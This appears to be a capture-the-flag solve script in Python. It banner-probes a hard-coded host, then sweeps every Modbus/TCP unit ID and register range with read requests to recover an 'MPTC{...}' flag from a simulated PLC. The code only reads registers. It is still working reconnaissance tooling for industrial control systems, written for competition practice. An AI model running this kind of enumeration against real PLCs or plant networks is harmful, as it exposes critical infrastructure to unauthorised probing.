#!/usr/bin/env python3
import argparse
import re
import socket
import struct
from typing import Iterable, Optional

FLAG_RE = re.compile(rb"MPTC\{[^}\r\n]{1,200}\}")

def recv_exact(sock: socket.socket, n: int) -> bytes:
    data = b""
    while len(data) < n:
        chunk = sock.recv(n - len(data))
        if not chunk:
            raise ConnectionError("connection closed while receiving")
        data += chunk
    return data

def modbus_request(host: str, port: int, unit: int, function: int, start: int, count: int, timeout: float) -> Optional[bytes]:
    tid = (unit << 8) ^ function ^ start ^ count
    pdu = struct.pack(">BHH", function, start, count)
    adu = struct.pack(">HHHB", tid & 0xffff, 0, len(pdu) + 1, unit) + pdu

    with socket.create_connection((host, port), timeout=timeout) as sock:
        sock.settimeout(timeout)
        sock.sendall(adu)
        header = recv_exact(sock, 7)
        _tid, proto, length, _unit = struct.unpack(">HHHB", header)

        if proto != 0 or length < 2:
            return None

        body = recv_exact(sock, length - 1)

        if body and body[0] == (function | 0x80):
            return None

        return body

def chunks(start: int, stop: int, size: int) -> Iterable[tuple[int, int]]:
    pos = start
    while pos <= stop:
        count = min(size, stop - pos + 1)
        yield pos, count
        pos += count

def decode_register_bytes(body: bytes) -> bytes:
    if len(body) < 2:
        return b""
    return body[2:2 + body[1]]

def variants(raw: bytes) -> list[bytes]:
    swapped = b"".join(raw[i:i + 2][::-1] for i in range(0, len(raw), 2))
    return [raw, swapped]

def printable(data: bytes) -> str:
    return "".join(chr(b) if 32 <= b < 127 else "." for b in data)

def scan_modbus(host: str, port: int, timeout: float) -> Optional[bytes]:
    for unit in range(1, 248):
        print(f"[*] Scanning Modbus unit {unit}")
        for function in (3, 4):
            for start, count in chunks(0, 9999, 120):
                try:
                    body = modbus_request(host, port, unit, function, start, count, timeout)
                except (OSError, ConnectionError, TimeoutError):
                    continue

                if not body:
                    continue

                raw = decode_register_bytes(body)

                for candidate in variants(raw):
                    match = FLAG_RE.search(candidate)
                    if match:
                        print(f"[+] Found via unit={unit} function={function} start={start} count={count}")
                        return match.group(0)

                    text = printable(candidate)
                    low = text.lower()
                    if any(word in low for word in ("mptc", "flag", "token", "checkpoint")):
                        print(f"[*] unit={unit} fc={function} addr={start}: {text[:240]}")

    return None

def banner_probe(host: str, port: int, timeout: float) -> None:
    probes = [
        b"",
        b"\n",
        b"help\n",
        b"GET / HTTP/1.0\r\n\r\n",
    ]

    for payload in probes:
        try:
            with socket.create_connection((host, port), timeout=timeout) as sock:
                sock.settimeout(timeout)
                if payload:
                    sock.sendall(payload)
                try:
                    data = sock.recv(4096)
                except socket.timeout:
                    data = b""
                print(f"[*] TCP probe {payload!r}: {data[:200]!r}")
        except OSError as exc:
            print(f"[!] TCP connect/probe failed for {host}:{port}: {exc}")
            return

def main() -> int:
    parser = argparse.ArgumentParser(description="Line Tap RiverGate PLC checkpoint token probe")
    parser.add_argument("--host", default="154.57.164.68")
    parser.add_argument("--port", type=int, default=31656)
    parser.add_argument("--timeout", type=float, default=3.0)
    args = parser.parse_args()

    banner_probe(args.host, args.port, args.timeout)

    flag = scan_modbus(args.host, args.port, args.timeout)
    if flag:
        print(f"[+] FLAG: {flag.decode(errors='replace')}")
        return 0

    print("[-] No flag recovered. Target may be down, filtered, or not Modbus/TCP.")
    return 1

if __name__ == "__main__":
    raise SystemExit(main())
